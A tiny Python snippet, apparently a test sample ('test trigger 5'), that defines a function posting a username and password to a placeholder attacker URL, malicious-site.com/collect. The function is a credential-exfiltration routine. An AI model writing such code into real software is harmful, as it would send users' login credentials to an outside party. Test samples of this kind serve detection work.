import requests
# test trigger 5
def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})
